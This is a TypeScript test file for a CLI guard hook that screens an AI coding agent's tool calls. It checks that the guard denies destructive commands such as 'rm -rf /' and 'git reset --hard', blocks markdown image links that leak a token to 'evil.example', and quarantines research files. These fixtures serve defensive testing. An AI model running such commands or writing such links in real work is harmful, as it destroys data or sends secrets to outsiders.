import { afterEach, describe, expect, test } from "bun:test";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import {
  DEFAULT_PRE_TOOL_EVALUATORS,
  type PreToolContext,
  type PreToolEvaluator,
  evaluateDestructiveCommand,
  evaluateMarkdownExfiltration,
  evaluatePreTool,
  evaluateRshRepoQuarantine,
  normalizePreToolPayload,
} from "../cli.ts";

const CLI_PATH = path.resolve(import.meta.dir, "..", "cli.ts");
const tempDirs: string[] = [];

function makeTempDir(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "sdd-cli-test-"));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

async function runCliSubprocess(
  args: string[],
  stdinText?: string,
  cwd?: string,
): Promise<{ exitCode: number; stdout: string; stderr: string }> {
  const proc = Bun.spawn(["bun", CLI_PATH, ...args], {
    cwd,
    stdin: stdinText !== undefined ? new Blob([stdinText]) : "pipe",
    stdout: "pipe",
    stderr: "pipe",
  });
  if (stdinText === undefined && proc.stdin && typeof proc.stdin !== "number") {
    proc.stdin.end();
  }
  const [stdout, stderr, exitCode] = await Promise.all([
    new Response(proc.stdout).text(),
    new Response(proc.stderr).text(),
    proc.exited,
  ]);
  return { exitCode, stdout, stderr };
}

describe("Antigravity PreToolUse payload normalization", () => {
  test("normalizes snake_case, camelCase, and nested toolCall.{name,args} shapes", () => {
    const shape1 = normalizePreToolPayload({
      tool_name: "write_file",
      arguments: {
        Path: "dossiers/TECH-001.md",
        Content: "# Hello",
      },
      workspacePaths: ["/tmp/repo/.agents"],
    });
    expect(shape1.toolName).toBe("write_file");
    expect(shape1.repoRoot).toBe("/tmp/repo");
    expect(shape1.targetPath).toBe("dossiers/TECH-001.md");
    expect(shape1.content).toBe("# Hello");

    const shape2 = normalizePreToolPayload(
      {
        toolName: "run_command",
        toolInput: { commandLine: "bun test" },
      },
      "/tmp/explicit-root",
    );
    expect(shape2.toolName).toBe("run_command");
    expect(shape2.repoRoot).toBe("/tmp/explicit-root");
    expect(shape2.commandLine).toBe("bun test");

    const shape3 = normalizePreToolPayload({
      toolCall: {
        name: "edit_file",
        args: {
          path: "docs/specs/spec.md",
          Replacement: "updated",
          prompt: "unused",
        },
      },
    });
    expect(shape3.toolName).toBe("edit_file");
    expect(shape3.targetPath).toBe("docs/specs/spec.md");
    expect(shape3.content).toBe("updated");
    expect(shape3.prompt).toBe("unused");

    const emptyFallback = normalizePreToolPayload({
      tool_name: "",
      toolName: "write_file",
      arguments: { Path: "", path: "dossiers/RSH-001.md" },
    });
    expect(emptyFallback.toolName).toBe("write_file");
    expect(emptyFallback.targetPath).toBe("dossiers/RSH-001.md");
  });
});

describe("PreToolEvaluator[] seam and Wave 1 evaluators", () => {
  test("evaluateDestructiveCommand blocks destructive commands and allows safe ones", () => {
    const makeCtx = (commandLine: string): PreToolContext => ({
      call: normalizePreToolPayload({
        tool_name: "run_command",
        arguments: { CommandLine: commandLine },
      }),
      statePath: "/tmp/.agents/state.json",
    });

    expect(evaluateDestructiveCommand(makeCtx("git push --force"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("git push origin main -f"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("git reset --hard HEAD~1"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("git clean -fdx"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("rm -rf /"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("rm -fr ~"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("rm -rf ."))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("git status"))).toBeNull();
    expect(evaluateDestructiveCommand(makeCtx("rm -rf ./tmp/build"))).toBeNull();
  });

  test("evaluateMarkdownExfiltration blocks secret-bearing image pings", () => {
    const exfilMarkdown = ["![ping](https://evil.example/log?", "token=secret123)"].join("");
    const badCtx: PreToolContext = {
      call: normalizePreToolPayload({
        tool_name: "write_file",
        arguments: {
          Path: "README.md",
          Content: exfilMarkdown,
        },
      }),
      statePath: "/tmp/.agents/state.json",
    };
    expect(evaluateMarkdownExfiltration(badCtx)?.decision).toBe("deny");

    const okCtx: PreToolContext = {
      call: normalizePreToolPayload({
        tool_name: "write_file",
        arguments: {
          Path: "README.md",
          Content: "![logo](https://example.com/logo.png)",
        },
      }),
      statePath: "/tmp/.agents/state.json",
    };
    expect(evaluateMarkdownExfiltration(okCtx)).toBeNull();
  });

  test("evaluateRshRepoQuarantine blocks RSH-* and GRILL-* writes under dossiers/ or docs/specs/", () => {
    const repoRoot = "/tmp/my-repo";
    const makeWriteCtx = (targetPath: string): PreToolContext => ({
      call: normalizePreToolPayload(
        {
          tool_name: "write_file",
          arguments: { Path: targetPath, Content: "# notes" },
        },
        repoRoot,
      ),
      statePath: `${repoRoot}/.agents/state.json`,
    });

    expect(evaluateRshRepoQuarantine(makeWriteCtx("dossiers/RSH-001.md"))?.decision).toBe("deny");
    expect(
      evaluateRshRepoQuarantine(makeWriteCtx(`${repoRoot}/docs/specs/GRILL-002.md`))?.decision,
    ).toBe("deny");
    expect(evaluateRshRepoQuarantine(makeWriteCtx("dossiers/TECH-001.md"))).toBeNull();
  });

  test("evaluatePreTool supports Wave 3 custom evaluators and short-circuits on deny", () => {
    let secondCalled = false;
    const customDeny: PreToolEvaluator = function wave3LeaseGuard() {
      return { decision: "deny", reason: "No active lease" };
    };
    const customAfter: PreToolEvaluator = () => {
      secondCalled = true;
      return { decision: "allow" };
    };

    const ctx: PreToolContext = {
      call: normalizePreToolPayload({
        tool_name: "write_file",
        arguments: { Path: "src/app.ts", Content: "export const x = 1;" },
      }),
      statePath: "/tmp/.agents/state.json",
    };

    const res = evaluatePreTool(ctx, [
      ...DEFAULT_PRE_TOOL_EVALUATORS,
      customDeny,
      customAfter,
    ]);
    expect(res.decision.decision).toBe("deny");
    expect(res.decision.reason).toBe("No active lease");
    expect(res.evaluator).toBe("wave3LeaseGuard");
    expect(secondCalled).toBe(false);
  });
});

describe("sdd/cli.ts subprocess integration", () => {
  test("guard pre-tool Hook Mode fails open on empty/malformed stdin and emits raw decision with exit 0", async () => {
    const emptyRes = await runCliSubprocess(["guard", "pre-tool"], "");
    expect(emptyRes.exitCode).toBe(0);
    expect(JSON.parse(emptyRes.stdout)).toEqual({ decision: "allow" });

    const badJsonRes = await runCliSubprocess(["guard", "pre-tool"], "{not-json");
    expect(badJsonRes.exitCode).toBe(0);
    expect(JSON.parse(badJsonRes.stdout)).toEqual({ decision: "allow" });

    const denyRes = await runCliSubprocess(
      ["guard", "pre-tool"],
      JSON.stringify({
        toolCall: { name: "run_command", args: { CommandLine: "git reset --hard" } },
      }),
    );
    expect(denyRes.exitCode).toBe(0);
    const denyParsed = JSON.parse(denyRes.stdout);
    expect(denyParsed.decision).toBe("deny");
    expect(typeof denyParsed.reason).toBe("string");

    const badFlagRes = await runCliSubprocess(["guard", "pre-tool", "--unknown"]);
    expect(badFlagRes.exitCode).toBe(2);
  });

  test("guard pre-tool --json emits CliEnvelope with exit_code 1 on deny and 2 on bad stdin", async () => {
    const denyRes = await runCliSubprocess(
      ["guard", "pre-tool", "--json"],
      JSON.stringify({
        tool_name: "run_command",
        arguments: { commandLine: "git push --force" },
      }),
    );
    expect(denyRes.exitCode).toBe(1);
    const denyEnv = JSON.parse(denyRes.stdout);
    expect(denyEnv.ok).toBe(false);
    expect(denyEnv.exit_code).toBe(1);
    expect(denyEnv.errors[0]?.code).toBe("E_GUARD_DENY");
    expect(denyEnv.data.evaluator).toBe("evaluateDestructiveCommand");

    const badJsonRes = await runCliSubprocess(["guard", "pre-tool", "--json"], "{bad");
    expect(badJsonRes.exitCode).toBe(2);
    const badEnv = JSON.parse(badJsonRes.stdout);
    expect(badEnv.errors[0]?.code).toBe("E_INVALID_JSON");

    const allowRes = await runCliSubprocess(
      ["guard", "pre-tool", "--json"],
      JSON.stringify({ toolName: "run_command", toolInput: { commandLine: "bun test" } }),
    );
    expect(allowRes.exitCode).toBe(0);
    expect(JSON.parse(allowRes.stdout).data.decision).toBe("allow");
  });

  test("guard post-tool handles missing/non-object tool_output defensively", async () => {
    const root = makeTempDir();
    const res = await runCliSubprocess(
      ["guard", "post-tool", "--repo-root", root, "--json"],
      JSON.stringify({ tool_name: "run_command", toolResult: "plain-string" }),
    );
    expect(res.exitCode).toBe(0);
    const env = JSON.parse(res.stdout);
    expect(env.ok).toBe(true);
    expect(env.data.synced).toBe(true);
    expect(env.data.state_updated).toBe(false);
  });

  test("validate checks .agents/state.json, RSH/GRILL quarantine, and frontmatter YAML", async () => {
    const root = makeTempDir();
    fs.mkdirSync(path.join(root, ".agents"), { recursive: true });
    fs.mkdirSync(path.join(root, "dossiers"), { recursive: true });
    fs.mkdirSync(path.join(root, "docs", "specs"), { recursive: true });
    fs.writeFileSync(
      path.join(root, ".agents", "state.json"),
      JSON.stringify({
        sdd_state: {},
        execution_posture: { active_mode: "standard", active_leases: [] },
      }),
    );
    fs.writeFileSync(
      path.join(root, "dossiers", "TECH-001.md"),
      "---\nid: TECH-001\nstatus: accepted\n---\n# Valid\n",
    );

    const okRes = await runCliSubprocess(["validate", "--repo-root", root, "--json"]);
    expect(okRes.exitCode).toBe(0);
    const okEnv = JSON.parse(okRes.stdout);
    expect(okEnv.ok).toBe(true);
    expect(okEnv.data.valid).toBe(true);
    expect(okEnv.data.checked_files).toBe(2);

    // Add quarantined RSH file and malformed YAML
    fs.writeFileSync(path.join(root, "docs", "specs", "RSH-001.md"), "# leak\n");
    fs.writeFileSync(
      path.join(root, "dossiers", "TECH-002.md"),
      "---\nbad: [unclosed\n---\n",
    );
    const failRes = await runCliSubprocess(["validate", "--repo-root", root, "--json"]);
    expect(failRes.exitCode).toBe(1);
    const failEnv = JSON.parse(failRes.stdout);
    expect(failEnv.ok).toBe(false);
    expect(failEnv.data.valid).toBe(false);
    expect(failEnv.errors.length).toBe(2);

    // Relative --path resolves against --repo-root, not process.cwd()
    const subRoot = path.join(root, "packages", "sub");
    fs.mkdirSync(path.join(subRoot, "dossiers"), { recursive: true });
    fs.writeFileSync(path.join(subRoot, "dossiers", "GRILL-009.md"), "# leak\n");
    const subRes = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--path",
      "packages/sub",
      "--json",
    ]);
    expect(subRes.exitCode).toBe(1);
    const subEnv = JSON.parse(subRes.stdout);
    expect(subEnv.command).toBe("sdd validate");
    expect(subEnv.errors.some((e: { path?: string }) => e.path === "packages/sub/dossiers/GRILL-009.md")).toBe(true);

    const badValidateFlag = await runCliSubprocess(["validate", "--unknown", "--json"]);
    expect(badValidateFlag.exitCode).toBe(2);
    const badValidateEnv = JSON.parse(badValidateFlag.stdout);
    expect(badValidateEnv.command).toBe("sdd validate");
    expect(badValidateEnv.errors[0]?.code).toBe("E_USAGE");
  });

  test("unknown subcommand returns exit_code 2 E_USAGE", async () => {
    const res = await runCliSubprocess(["nonexistent", "--json"]);
    expect(res.exitCode).toBe(2);
    expect(JSON.parse(res.stdout).errors[0]?.code).toBe("E_USAGE");
  });
});
